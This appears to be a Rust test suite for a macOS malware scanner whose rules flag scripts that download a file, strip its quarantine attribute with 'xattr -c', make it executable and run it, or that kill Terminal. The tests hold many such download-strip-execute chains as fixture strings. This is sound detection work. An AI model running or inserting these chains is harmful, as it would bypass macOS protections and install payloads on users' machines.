        let or = "F=/tmp/x; true || F=$HOME/x; curl -o \"$F\" U; xattr -c \"$F\"; chmod +x \"$F\"; \"$F\"";
        assert_eq!(weight(or), 15);
        let cond =
            "F=/tmp/x\nif false; then F=$HOME/x; fi\ncurl -o $F U\nxattr -c $F\nchmod +x $F\n$F";
        assert_eq!(weight(cond), 15);
        let sub = "TMPDIR=$HOME/t\ncurl -o $TMPDIR/x U\nxattr -c $TMPDIR/x\nchmod +x $TMPDIR/x\n$TMPDIR/x";
        assert_eq!(weight(sub), 15);
        // `cd` into either candidate keeps the temp meaning.
        let cd = "D=/tmp\nD=$HOME\ncd $D\ncurl -o x U\nxattr -c x\nchmod +x x\n./x";
        assert_eq!(weight(cd), 15);
    }

    /// Variable count, candidates, name and value sizes are capped.
    #[test]
    fn variable_caps() {
        let mut s = String::new();
        for i in 0..MAX_VARS + 10 {
            s.push_str(&format!("V{i}=/tmp/v{i}\n"));
        }
        s.push_str("curl -o $V0 U; xattr -c $V0; chmod +x $V0; $V0\n");
        assert_eq!(weight(&s), 15);
        let last = format!("V{}", MAX_VARS + 5);
        let s = format!("{s}curl -o ${last} U; xattr -c ${last}; chmod +x ${last}; ${last}\n");
        let mut chain = Chain::default();
        run_text(&s, 0, &mut chain);
        assert_eq!(chain.vars.len(), MAX_VARS);
        let long = "N".repeat(MAX_VAR_NAME + 1);
        let mut chain = Chain::default();
        run_text(
            &format!("{long}=/tmp/x\nW={}", "a".repeat(5000)),
            0,
            &mut chain,
        );
        assert_eq!(chain.vars.len(), 1);
        assert_eq!(chain.vars[0].1[0].len(), MAX_VAR_VALUE);
        let many: String = (0..20).map(|i| format!("W=/tmp/{i}\n")).collect();
        let mut chain = Chain::default();
        run_text(&many, 0, &mut chain);
        assert_eq!(chain.vars[0].1.len(), MAX_CANDIDATES);
        assert_eq!(chain.vars[0].1[0], "/tmp/0");
        assert_eq!(chain.vars[0].1[MAX_CANDIDATES - 1], "/tmp/19");
    }

    /// Variants are charged to the command and byte budgets, so nested
    /// `sh -c` over a many-valued variable stays bounded.
    #[test]
    fn fanout_budget() {
        let p = "$A".repeat(2000);
        let line = format!("sh -c \"sh -c 'sh -c \\\"sh -c {p}\\\" {p}' {p}\" {p}\n");
        let text = format!("A='$A'\nA=1\nA=2\nA=3\n{}", line.repeat(200));
        let mut chain = Chain::default();
        run_text(&text, 0, &mut chain);
        assert!(chain.fan_bytes > 0);
        assert!(chain.commands <= MAX_COMMANDS);
        assert!(chain.fan_bytes <= MAX_FAN_BYTES + MAX_COMBOS * MAX_COMMAND_BYTES);
    }

    /// With the fan-out budget spent, commands run once on their raw tokens.
    #[test]
    fn fanout_spent() {
        let mut chain = Chain {
            fan_bytes: MAX_FAN_BYTES,
            ..Chain::default()
        };
        run_text("TMPDIR=$HOME/t\nF=/tmp/x\nF=/opt/x", 0, &mut chain);
        run_text(
            "curl -o $TMPDIR/x U; xattr -c $TMPDIR/x; chmod +x $TMPDIR/x; $TMPDIR/x",
            0,
            &mut chain,
        );
        assert_eq!(best_match(&chain).map(|(w, _)| w), Some(15));
    }

    /// Fan-out and output are bounded and values are not re-expanded.
    #[test]
    fn expand_bounded() {
        let vars = vec![
            ("A".to_string(), vec!["$B".to_string()]),
            ("B".to_string(), vec!["b".repeat(MAX_VAR_VALUE)]),
            ("C".to_string(), (0..4).map(|i| format!("c{i}")).collect()),
        ];
        assert_eq!(expand_variants("$A", &vars), ["$B"]);
        assert_eq!(expand_variants("${A}x$", &vars), ["$Bx$"]);
        assert_eq!(expand_variants("${A", &vars), ["${A"]);
        assert_eq!(expand_variants("$1é$", &vars), ["$1é$"]);
        assert_eq!(expand_variants("$C", &vars).len(), 4);
        assert_eq!(expand_variants("$C$C$C", &vars).len(), MAX_VARIANTS);
        assert_eq!(expand_variants("$TMPDIR/x", &vars), ["$TMPDIR/x"]);
        let big = "$B".repeat(MAX_COMMAND_BYTES / 2);
        let max_refs = MAX_EXPANDED / MAX_VAR_VALUE + 1;
        for v in expand_variants(&big, &vars) {
            assert!(v.matches(&"b".repeat(MAX_VAR_VALUE)).count() <= max_refs);
        }
    }

    /// A `mktemp` result is a temp-dir target through a variable or cwd.
    #[test]
    fn mktemp_target() {
        let tick = "T=`mktemp`; curl -o $T U; xattr -c $T; chmod +x $T; $T";
        assert_eq!(weight(tick), 15);
        let var = "T=$(mktemp -t x)\ncurl -o \"$T\" U\nxattr -c \"$T\"\nchmod +x \"$T\"\n\"$T\" go";
        assert_eq!(weight(var), 10);
        let dir = "D=\"$(mktemp -d)\"; cd \"$D\"; curl -o x U; xattr -c x; chmod +x x; ./x";
        assert_eq!(weight(dir), 15);
        let sub =
            "D=$(mktemp -d)\ncurl -o \"$D/x\" U\nxattr -c \"$D/x\"\nchmod +x \"$D/x\"\n\"$D/x\"";
        assert_eq!(weight(sub), 15);
        // `${TMPDIR:-/tmp}` in a template keeps its temp meaning.
        let tpl =
            "T=$(mktemp \"${TMPDIR:-/tmp}/x.XXXX\")\ncurl -o $T U; xattr -c $T; chmod +x $T; $T";
        assert_eq!(weight(tpl), 15);
    }

    /// Each bare `mktemp` is its own file.
    #[test]
    fn mktemp_distinct() {
        let two =
            "A=$(mktemp); B=$(mktemp); curl -o \"$A\" U; xattr -c \"$B\"; chmod +x \"$B\"; \"$B\"";
        assert_eq!(weight(two), 0);
        let same =
            "A=$(mktemp); B=$(mktemp); curl -o \"$B\" U; xattr -c \"$B\"; chmod +x \"$B\"; \"$B\"";
        assert_eq!(weight(same), 15);
        // The numbering runs across lines.
        let lines = "A=$(mktemp)\nB=$(mktemp -p /tmp)\ncurl -o $A U; xattr -c $B; chmod +x $B; $B";
        assert_eq!(weight(lines), 0);
        let mut n = 0;
        assert_eq!(mktemp_path("", &mut n), "$TMPDIR/.mktemp1");
        assert_eq!(mktemp_path("-p /tmp/", &mut n), "/tmp/.mktemp2");
    }

    /// Substitution only adds steps: text inside quotes or after a stray
    /// opener cannot swallow the commands around it.
    #[test]
    fn mktemp_swallow() {
        let s =
            "curl -o /tmp/x U; echo '$(mktemp'; xattr -c /tmp/x; chmod +x /tmp/x; /tmp/x; echo ')'";
        assert_eq!(weight(s), 15);
        let tick =
            "curl -o /tmp/x U; echo '`mktemp'; xattr -c /tmp/x; chmod +x /tmp/x; /tmp/x; echo '`'";
        assert_eq!(weight(tick), 15);
        // The temp meaning comes from a substitution earlier on the line.
        let late =
            "T=$(mktemp); curl -o $T U; echo '$(mktemp '; xattr -c $T; chmod +x $T; $T; echo ')'";
        assert_eq!(weight(late), 15);
        let ws = "curl -o /tmp/x U; echo \"$(mktemp \"; xattr -c /tmp/x; chmod +x /tmp/x; /tmp/x; echo \")\"";
        assert_eq!(weight(ws), 15);
    }

    /// A call holding another substitution is left alone; odd forms are safe.
    #[test]
    fn mktemp_nested() {
        let mut n = 0;
        let nested = "x=$(mktemp -p $(dirname y)) z";
        assert_eq!(subst_mktemp(nested, &mut n), nested);
        let tick = "x=$(mktemp -p `dirname y`) z";
        assert_eq!(subst_mktemp(tick, &mut n), tick);
        for odd in [
            "'$(mktemp)'",
            "$(mktemp -p a\nb)",
            "$(mktemp 'x)",
            "$(mktemp \"x)",
        ] {
            assert_eq!(subst_mktemp(odd, &mut n), odd, "{odd}");
        }
        assert_eq!(n, 0);
        let ok = subst_mktemp("\"$(mktemp -d)\" '$(mktemp)' `mktemp`", &mut n);
        assert_eq!(ok, "\"$TMPDIR/.mktemp1\" '$(mktemp)' $TMPDIR/.mktemp2");
        assert_eq!(subst_mktemp("a $(mktempx) b", &mut n), "a $(mktempx) b");
        assert_eq!(subst_mktemp("a $(mktemp -d", &mut n), "a $(mktemp -d");
        assert_eq!(subst_mktemp("a `mktemp", &mut n), "a `mktemp");
    }

    /// Redirections and `||` fallbacks inside the call keep its temp meaning.
    #[test]
    fn mktemp_fallbacks() {
        let tail = "; curl -o $T U; xattr -c $T; chmod +x $T; $T";
        for call in [
            "T=$(mktemp -d 2>&1)",
            "T=$(mktemp -d 2>/dev/null)",
            "T=$(mktemp -d 2> /dev/null)",
            "T=$(mktemp -d 2>/dev/null || echo /opt/y)",
            "T=$(mktemp /tmp/x.XXXX || exit 1)",
        ] {
            assert_eq!(weight(&format!("{call}{tail}")), 15, "{call}");
        }
    }

    /// `mktemp` into another directory is not a temp dir.
    #[test]
    fn mktemp_elsewhere() {
        let home = "T=$(mktemp -p $HOME/bin)\ncurl -o $T U; xattr -c $T; chmod +x $T; $T";
        assert_eq!(weight(home), 0);
        let tpl = "T=$(mktemp /opt/x.XXXX)\ncurl -o $T U; xattr -c $T; chmod +x $T; $T";
        assert_eq!(weight(tpl), 0);
        let log = "T=$(mktemp /opt/x.XXXX 2> /tmp/log)\ncurl -o $T U; xattr -c $T; chmod +x $T; $T";
        assert_eq!(weight(log), 0);
        let in_tmp = "T=$(mktemp -p /tmp)\ncurl -o $T U; xattr -c $T; chmod +x $T; $T";
        assert_eq!(weight(in_tmp), 15);
    }

    /// Substitutions per line are capped and the pass stays linear.
    #[test]
    fn mktemp_cap() {
        let mut n = 0;
        let line = "$(mktemp) ".repeat(MAX_MKTEMP + 10);
        let out = subst_mktemp(&line, &mut n);
        assert_eq!(out.matches("$TMPDIR/.mktemp").count(), MAX_MKTEMP);
        assert_eq!(out.matches("$(mktemp)").count(), 10);
        assert_eq!(n, MAX_MKTEMP);
        let open = "$(mktemp x ".repeat(100_000);
        assert_eq!(subst_mktemp(&open, &mut n), open);
        let far = format!("$(mktemp {}) x", "a ".repeat(MAX_MKTEMP_SPAN));
        assert_eq!(subst_mktemp(&far, &mut n), far);
    }

    /// Output-directory flags place the download under that directory.
    #[test]
    fn output_dir_flags() {
        let u = "https://example.invalid/tool";
        let t = |cmd: &str, args: &[&str]| download_targets(cmd, &v(args));
        assert_eq!(
            t("curl", &["--output-dir", "/tmp/d", "-O", u]),
            ["/tmp/d/tool"]
        );
        assert_eq!(
            t("curl", &["--output-dir=/tmp/d/", "--remote-name", u]),
            ["/tmp/d/tool"]
        );
        assert_eq!(
            t(
                "curl",
                &["-fsSL", "--remote-name-all", "--output-dir", "/tmp", u]
            ),
            ["/tmp/tool"]
        );
        assert_eq!(
            t("curl", &["--output-dir", "/tmp/d", "-o", "x", u]),
            ["/tmp/d/x"]
        );
        assert_eq!(
            t("curl", &["--output-dir", "/tmp/d", "-o", "/opt/x", u]),
            ["/opt/x"]
        );
        assert!(t("curl", &["--output-dir", "/tmp", "-o", "-", u]).is_empty());
        assert_eq!(t("wget", &["-P", "/tmp/d", u]), ["/tmp/d/tool"]);
        assert_eq!(t("wget", &["-qP/tmp/d", u]), ["/tmp/d/tool"]);
        assert_eq!(
            t("wget", &["--directory-prefix", "/tmp/d", u]),
            ["/tmp/d/tool"]
        );
        assert_eq!(
            t("wget", &["--directory-prefix=/tmp/d", u]),
            ["/tmp/d/tool"]
        );
        assert_eq!(t("wget", &["-q", "-P", "/tmp/d", "-O", "f", u]), ["f"]);
        // No resolvable name, no target.
        assert!(t(
            "curl",
            &["--output-dir", "/tmp", "-O", "https://example.invalid/"]
        )
        .is_empty());
        assert!(t("curl", &["--output-dir", "/tmp", u]).is_empty());
    }

    /// The directory flags feed the whole chain.
    #[test]
    fn output_dir_chain() {
        let c = "curl -fsSL --output-dir $TMPDIR -O https://example.invalid/tool\nxattr -c $TMPDIR/tool\nchmod +x $TMPDIR/tool\n$TMPDIR/tool";
        assert_eq!(weight(c), 15);
        let w = "wget -q -P /tmp/d https://example.invalid/tool; xattr -c /tmp/d/tool; chmod +x /tmp/d/tool; /tmp/d/tool -x";
        assert_eq!(weight(w), 10);
        let all = "D=$(mktemp -d); curl --output-dir \"$D\" --remote-name-all https://example.invalid/tool; xattr -c $D/tool; chmod +x $D/tool; $D/tool";
        assert_eq!(weight(all), 15);
        let home = "curl --output-dir $HOME/bin -O https://example.invalid/tool; xattr -c $HOME/bin/tool; chmod +x $HOME/bin/tool; $HOME/bin/tool";
        assert_eq!(weight(home), 0);
        // A later step on another path is not the chain.
        let other = "curl --output-dir /tmp/d -O https://example.invalid/tool; xattr -c /tmp/tool; chmod +x /tmp/tool; /tmp/tool";
        assert_eq!(weight(other), 0);
    }

    /// `--output-dir $D -o $F` with several values each is tried crossed, not
    /// paired by index.
    #[test]
    fn cross_pairing() {
        let head = "D=/var/tmp\nD=$HOME\nF=x\nF=y\ncurl --output-dir $D -o $F U\n";
        // Only D's first value with F's second names this file.
        let hit = format!("{head}xattr -c /var/tmp/y; chmod +x /var/tmp/y; /var/tmp/y");
        assert_eq!(weight(&hit), 15);
        let miss = format!("{head}xattr -c /var/tmp/z; chmod +x /var/tmp/z; /var/tmp/z");
        assert_eq!(weight(&miss), 0);
        // Index-paired values are still tried.
        let paired = format!("{head}xattr -c /var/tmp/x; chmod +x /var/tmp/x; /var/tmp/x");
        assert_eq!(weight(&paired), 15);
    }

    /// The product of many-valued tokens stays within `MAX_COMBOS`, and every
    /// token's every value is still tried.
    #[test]
    fn combo_cap() {
        let per: Vec<Vec<String>> = (0..6).map(|_| v(&["a", "b", "c", "d"])).collect();
        let picks = combos(&per);
        assert_eq!(picks.len(), MAX_COMBOS);
        for t in 0..per.len() {
            for i in 0..4 {
                assert!(picks.iter().any(|p| p[t] == i), "token {t} value {i}");
            }
        }
        let mut seen = picks.clone();
        seen.sort();
        seen.dedup();
        assert_eq!(seen.len(), picks.len());
        assert_eq!(combos(&[]).len(), 1);
        assert_eq!(combos(&[v(&["a"]), v(&["b"])]).len(), 1);
    }

    /// A binary or documentation file never runs the strip scan.
    #[test]
    fn binary_not_scanned() {
        let mut body = vec![0xcf, 0xfa, 0xed, 0xfe, 0, 0, 0, 0];
        body.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        let ctx = ScanContext::from_embedded_bytes("x.bin", body, false);
        let (hits, _) = scan_hits(&ctx).expect("scanned");
        assert!(hits.strip.off);
        assert!(hits.strip.state.downloads.is_empty());
        assert_eq!(hits.strip.weight, 0);
        let text = format!("#!/bin/sh\n{CHAIN}/tmp/x\n").into_bytes();
        let ctx = ScanContext::from_embedded_bytes("x.sh", text, false);
        let (hits, _) = scan_hits(&ctx).expect("scanned");
        assert_eq!(hits.strip.weight, 15);
    }

    /// Filler a window carries between steps: no `curl`, `xattr` or `=`.
    fn filler() -> String {
        "echo padding line\n".repeat(200)
    }

    /// Feeds `windows` to [`scan`] in order, with partial lines at inner edges.
    fn stream(windows: &[String]) -> StripHits {
        let mut hits = StripHits::default();
        for (i, w) in windows.iter().enumerate() {
            let (first, last) = (i == 0, i + 1 == windows.len());
            // Real windows are cut mid-line at a non-real edge.
            let cut = format!(
                "{}{w}{}",
                if first { "" } else { "cut-start\n" },
                if last { "" } else { "\ncut-end" }
            );
            scan(cut.as_bytes(), first, last, &mut hits);
        }
        hits
    }

    /// Download, strip, chmod and run in four windows still make the chain.
    #[test]
    fn windows_chain() {
        let hits = stream(&[
            "curl -o /tmp/x https://example.invalid/x\n".into(),
            filler(),
            "xattr -c /tmp/x\n".into(),
            filler(),
            "chmod +x /tmp/x\n".into(),
            filler(),
            "/tmp/x\n".into(),
        ]);
        assert_eq!(hits.weight, 15);
        assert_eq!(hits.target, "/tmp/x");
        // A step missing from every window is no chain.
        let hits = stream(&[
            "curl -o /tmp/x https://example.invalid/x\n".into(),
            filler(),
            "chmod +x /tmp/x\n/tmp/x\n".into(),
        ]);
        assert_eq!(hits.weight, 0);
        assert!(!hits.lost());
    }

    /// Assignments and a `cd` made in earlier windows still apply.
    #[test]
    fn windows_state() {
        let hits = stream(&[
            "STAGE=/tmp/helper\ncd /var/tmp\n".into(),
            filler(),
            "curl -o $STAGE https://example.invalid/h\ncurl -O https://example.invalid/y\n".into(),
            filler(),
            "xattr -c $STAGE\nchmod +x $STAGE\n$STAGE --go\n".into(),
        ]);
        assert_eq!(hits.weight, 10);
        assert_eq!(hits.target, "/tmp/helper");
        let hits = stream(&[
            "cd /tmp\n".into(),
            filler(),
            "curl -o y https://example.invalid/y\nxattr -c y\n".into(),
            filler(),
            "chmod +x y\n./y\n".into(),
        ]);
        assert_eq!(hits.weight, 15);
    }

    /// Window order does not matter: chmod and run may precede the download,
    /// and an assignment behind `&&` still applies later.
    #[test]
    fn windows_any_order() {
        let hits = stream(&[
            "chmod +x /tmp/x\n/tmp/x\n".into(),
            filler(),
            "curl -o /tmp/x https://example.invalid/x\nxattr -c /tmp/x\n".into(),
        ]);
        assert_eq!(hits.weight, 15);
        let hits = stream(&[
            "true && STAGE=/tmp/h\n(cd /tmp; true)\n".into(),
            filler(),
            "curl -o $STAGE U\nxattr -c $STAGE\nchmod +x $STAGE\n$STAGE\n".into(),
        ]);
        assert_eq!(hits.weight, 15);
    }

    /// A dropped step could have made a stronger chain, so a weaker match
    /// found after a drop is marked incomplete; a full-strength one is not.
    #[test]
    fn cap_weaker_match() {
        let junk: String = (0..MAX_TRACKED + 1)
            .map(|i| format!("curl -o /tmp/j{i} U\n"))
            .collect();
        let chain =
            |p: &str, run: &str| format!("curl -o {p} U\nxattr -c {p}\nchmod +x {p}\n{run}\n");
        let weaker = format!(
            "{}{junk}{}",
            chain("/tmp/a", "/tmp/a"),
            chain("/tmp/b", "/tmp/b --go")
        );
        let ctx = ScanContext::from_embedded_bytes("a.sh", weaker.into_bytes(), false);
        let sig = QuarantineStripRule.evaluate(&ctx).expect("applicable");
        assert_eq!(sig.expect("fires").weight, 10);
        assert!(ctx.marked_incomplete("quarantine-strip-exec"));
        let full = format!("{junk}{}", chain("/tmp/b", "/tmp/b"));
        let ctx = ScanContext::from_embedded_bytes("b.sh", full.into_bytes(), false);
        assert_eq!(
            QuarantineStripRule.evaluate(&ctx).unwrap().unwrap().weight,
            15
        );
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
    }

    /// A line cut at a window edge is skipped, so a run with arguments split
    /// after its path is not read as one with none.
    #[test]
    fn windows_edge_lines() {
        let head = "curl -o /tmp/x U\nxattr -c /tmp/x\nchmod +x /tmp/x\n";
        let mut hits = StripHits::default();
        scan(format!("{head}/tmp/x ").as_bytes(), true, false, &mut hits);
        assert_eq!(hits.weight, 0);
        assert!(hits.state.runs.is_empty());
        // The overlap replays the line whole at the start of the next window.
        scan(b"cut\n/tmp/x --go\n", false, true, &mut hits);
        assert_eq!(hits.weight, 10);
        // A non-first window starts after its first newline.
        let mut hits = StripHits::default();
        scan(b"/tmp/hel\nxattr -c /tmp/x\n", false, true, &mut hits);
        assert_eq!(hits.state.strips, vec!["/tmp/x".to_string()]);
        assert_eq!(whole_lines(b"abc", false, true), b"abc");
        assert_eq!(whole_lines(b"abc", true, false), b"abc");
        assert_eq!(whole_lines(b"a\nb\nc", false, false), b"b\n");
    }

    /// A line longer than the overlap is never seen whole, so its edge
    /// segments are kept: a chain on one such line still matches.
    #[test]
    fn windows_long_line() {
        let long = "true; ".repeat(STREAM_OVERLAP / 6 + 10);
        let w1 = format!("echo a\ncurl -o /tmp/x U; xattr -c /tmp/x; chmod +x /tmp/x; {long}");
        let w2 = format!("{long}/tmp/x\n");
        let mut hits = StripHits::default();
        scan(w1.as_bytes(), true, false, &mut hits);
        scan(w2.as_bytes(), false, true, &mut hits);
        assert_eq!(hits.weight, 15);
        assert_eq!(whole_lines(long.as_bytes(), false, false), long.as_bytes());
    }

    /// Unrelated absolute commands do not crowd the lists or mark the scan
    /// incomplete; ones that could pair are kept.
    #[test]
    fn runs_filtered() {
        let flood: String = (0..300)
            .map(|i| {
                format!(
                    "/usr/local/bin/foo-{i}\nchmod +x /usr/local/bin/foo-{i}\nxattr -c /opt/f{i}\n"
                )
            })
            .collect();
        let body = format!("curl -o /tmp/dl U\n{flood}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        assert!(QuarantineStripRule.evaluate(&ctx).unwrap().is_none());
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
        let mut chain = Chain::default();
        run_text("/tmp/a\n./b\n$C/d\n/opt/e\n", 0, &mut chain);
        let runs: Vec<&str> = chain.runs.iter().map(|(r, _)| r.as_str()).collect();
        assert_eq!(runs, ["/tmp/a", "b", "$C/d"]);
    }

    /// Variable names dropped for `MAX_VARS` make the scan incomplete, never
    /// clean; a chain through a tracked name still matches.
    #[test]
    fn vars_overflow() {
        let junk: String = (0..MAX_VARS).map(|i| format!("J{i}=/opt/j{i}\n")).collect();
        let tail = "curl -o $STAGE U\nxattr -c $STAGE\nchmod +x $STAGE\n$STAGE\n";
        let body = format!("{junk}STAGE=/tmp/h\n{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        let fired = matches!(QuarantineStripRule.evaluate(&ctx), Ok(Some(_)));
        assert!(fired || ctx.marked_incomplete("quarantine-strip-exec"));
        let ok = format!("STAGE=/tmp/h\n{junk}{tail}");
        assert!(eval("b.sh", ok.as_bytes()).is_some());
    }

    /// A script with ~100 variable names, as real stealers have, still reads
    /// complete when its chain runs with arguments (macsync-mb-06).
    #[test]
    fn many_vars_complete() {
        let junk: String = (0..100).map(|i| format!("J{i}=/opt/j{i}\n")).collect();
        let tail = "curl -o $STAGE U\nxattr -c $STAGE\nchmod +x $STAGE\n$STAGE --go\n";
        let body = format!("{junk}STAGE=/tmp/h\n{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", body.into_bytes(), false);
        assert!(matches!(QuarantineStripRule.evaluate(&ctx), Ok(Some(_))));
        assert!(!ctx.marked_incomplete("quarantine-strip-exec"));
    }

    /// The overlap replays steps; they are not tracked twice.
    #[test]
    fn windows_overlap() {
        let w = format!("{CHAIN}/tmp/x\n");
        let hits = stream(&[w.clone(), w.clone(), w]);
        assert_eq!(hits.state.downloads.len(), 1);
        assert_eq!(hits.state.runs.len(), 1);
        assert_eq!(hits.weight, 15);
    }

    /// Past `MAX_TRACKED` the oldest entry goes, and that is reported as lost.
    #[test]
    fn state_cap() {
        let junk = |from: usize, n: usize| -> String {
            (from..from + n)
                .map(|i| format!("curl -o /tmp/j{i} https://example.invalid/j\n"))
                .collect()
        };
        let hits = stream(&[junk(0, MAX_TRACKED), junk(MAX_TRACKED, 10)]);
        assert_eq!(hits.state.downloads.len(), MAX_TRACKED);
        assert_eq!(hits.state.downloads[0], "/tmp/j10");
        assert!(hits.lost());
        // Many distinct relative strips before any download are not lost steps.
        let strips: String = (0..MAX_TRACKED + 5)
            .map(|i| format!("xattr -c s{i}\n"))
            .collect();
        let hits = stream(&[strips]);
        assert_eq!(hits.state.strips.len(), MAX_TRACKED);
        assert!(!hits.lost());
        // A path past `MAX_ENTRY` is not stored.
        let long = format!("curl -o /tmp/{} U\n", "a".repeat(MAX_ENTRY));
        let hits = stream(&[long]);
        assert!(hits.state.downloads.is_empty());
        assert!(hits.lost());
    }

    /// Carried state never exceeds its bound, however much a script feeds it.
    #[test]
    fn state_bound() {
        let mut hits = StripHits::default();
        for round in 0..20 {
            let w: String = (0..MAX_TRACKED)
                .map(|i| {
                    let p = format!("/tmp/{round}-{i}-{}", "p".repeat(900));
                    format!("curl -o {p} U\nxattr -c {p}\nchmod +x {p}\n{p}\n")
                })
                .collect();
            scan(w.as_bytes(), false, false, &mut hits);
        }
        let s = &hits.state;
        for n in [
            s.downloads.len(),
            s.strips.len(),
            s.chmods.len(),
            s.runs.len(),
        ] {
            assert!(n <= MAX_TRACKED);
        }
        let bytes: usize = s
            .downloads
            .iter()
            .chain(&s.strips)
            .chain(&s.chmods)
            .map(String::len)
            .sum::<usize>()
            + s.runs.iter().map(|(r, _)| r.len()).sum::<usize>();
        assert!(bytes <= 4 * MAX_TRACKED * MAX_ENTRY);
        assert!(hits.lost());
    }

    /// A chain whose download was dropped for a cap is "could not check",
    /// not "clean"; one that survives still fires.
    #[test]
    fn cap_not_clean() {
        let junk: String = (0..MAX_TRACKED + 1)
            .map(|i| format!("curl -o /tmp/j{i} U\n"))
            .collect();
        let tail = "xattr -c /tmp/x\nchmod +x /tmp/x\n/tmp/x\n";
        let first = format!("curl -o /tmp/x U\n{junk}{tail}");
        let ctx = ScanContext::from_embedded_bytes("a.sh", first.into_bytes(), false);
        assert!(matches!(
            QuarantineStripRule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
        let last = format!("{junk}curl -o /tmp/x U\n{tail}");
        assert!(eval("b.sh", last.as_bytes()).is_some());
    }

    fn eval(name: &str, body: &[u8]) -> Option<MatchedSignal> {
        let ctx = ScanContext::from_embedded_bytes(name, body.to_vec(), false);
        QuarantineStripRule.evaluate(&ctx).expect("applicable")
    }

    /// The rule reports the tier and the target.
    #[test]
    fn rule_signal() {
        let body = format!("#!/bin/sh\n{CHAIN}/tmp/x\n");
        let sig = eval("x.sh", body.as_bytes()).expect("fires");
        assert_eq!(sig.id, "quarantine-strip-exec");
        assert_eq!(sig.weight, 15);
        assert!(sig.description.contains("/tmp/x"));
        assert!(sig.description.contains("no arguments"));
    }

    /// Strings scattered in a binary are not a script.
    #[test]
    fn binary_ignored() {
        let mut body = vec![0u8; 600];
        body.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("x.bin", &body).is_none());
    }

    /// A non-ASCII header comment, even one cut mid-character at the
    /// prefix end, is still script text (#508).
    #[test]
    fn non_ascii_header() {
        let body = format!(
            "#!/bin/sh\n# {}\n{CHAIN}/tmp/x\n",
            "日本語のコメント".repeat(20)
        );
        assert!(eval("x.sh", body.as_bytes()).is_some());
        let mut cut = b"#!/bin/sh\n# a".to_vec();
        while cut.len() < 511 {
            cut.extend_from_slice("é".as_bytes());
        }
        assert_eq!(cut.len(), 511);
        cut.extend_from_slice("é\n".as_bytes());
        cut.extend_from_slice(format!("{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("y.sh", &cut).is_some());
        let mut stray = format!("#!/bin/sh\n# {}", "日本語".repeat(40)).into_bytes();
        stray.push(0xE9);
        stray.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("z.sh", &stray).is_some());
    }

    /// Valid UTF-8 that is mostly control characters is still not text.
    #[test]
    fn control_prefix_ignored() {
        let mut body = "\u{1}\u{85}".repeat(150).into_bytes();
        body.extend_from_slice(format!("\n{CHAIN}/tmp/x\n").as_bytes());
        assert!(eval("x.bin", &body).is_none());
    }

    /// A match in documentation is not run by anything.
    #[test]
    fn docs_ignored() {
        let body = format!("{CHAIN}/tmp/x\n");
        assert!(eval("README.md", body.as_bytes()).is_none());
    }

    /// File-controlled target text is escaped in the description.
    #[test]
    fn target_escaped() {
        let t = "'/tmp/a,b;c'";
        let body = format!("curl -o {t} U && xattr -c {t} && chmod +x {t} && {t}\n");
        let sig = eval("x.sh", body.as_bytes()).expect("fires");
        assert!(sig.description.contains("/tmp/a%2Cb%3Bc"));
    }
}

mod terminal_kill {
    use crate::engine::evaluate::Rule;
    use crate::rules::text::terminal_kill::{scan, KillHits, TerminalKillRule, MAX_MATCH};
    use crate::ScanContext;

    fn hit(text: &str) -> bool {
        let ctx = ScanContext::from_embedded_bytes("x.sh", text.as_bytes().to_vec(), false);
        TerminalKillRule
            .evaluate(&ctx)
            .expect("applicable")
            .is_some()
    }

    /// Plain, optioned, quoted, absolute-path and AppleScript forms fire.
    #[test]
    fn forms_fire() {
        assert!(hit("killall Terminal"));
        assert!(hit("killall Terminal\n"));
        assert!(hit("pkill -9 Terminal"));
        assert!(hit("pkill -9  -KILL\tTerminal;"));
        assert!(hit("/usr/bin/killall 'Terminal'"));
        assert!(hit("do shell script \"killall Terminal\""));
        assert!(hit("x\0killall Terminal\0y"));
    }

    /// Longer names, other words and bare text do not fire.
    #[test]
    fn near_misses() {
        assert!(!hit("killall TerminalHelper"));
        assert!(!hit("killall Terminal.app"));
        assert!(!hit("killall Terminal_x"));
        assert!(!hit("mykillall Terminal"));
        assert!(!hit("my-pkill Terminal"));
        assert!(!hit("killall terminal"));
        assert!(!hit("killall Finder"));
        assert!(!hit("pkill -a -b -c Terminal"));
        assert!(!hit("pkill -123456789 Terminal"));
        assert!(!hit("killall    \n Terminal"));
        assert!(!hit("killallTerminal"));
        assert!(!hit("open -a Terminal"));
        assert!(!hit("Terminal"));
    }

    /// Scans `text` as two overlapping windows split at `cut`.
    fn split_hit(text: &[u8], cut: usize) -> bool {
        let mut hits = KillHits::default();
        scan(&text[..cut], true, false, &mut hits);
        scan(
            &text[cut.saturating_sub(MAX_MATCH)..],
            false,
            true,
            &mut hits,
        );
        hits.found
    }

    /// A match straddling a window edge is found; a near miss cut at the
    /// edge is not.
    #[test]
    fn across_windows() {
        let text = b"xx killall Terminal";
        for cut in 1..text.len() {
            assert!(split_hit(text, cut), "cut {cut}");
        }
        for text in [&b"xx killall TerminalHelper"[..], b"mykillall Terminal x"] {
            for cut in 1..text.len() {
                assert!(!split_hit(text, cut), "cut {cut}");
            }
        }
    }
}
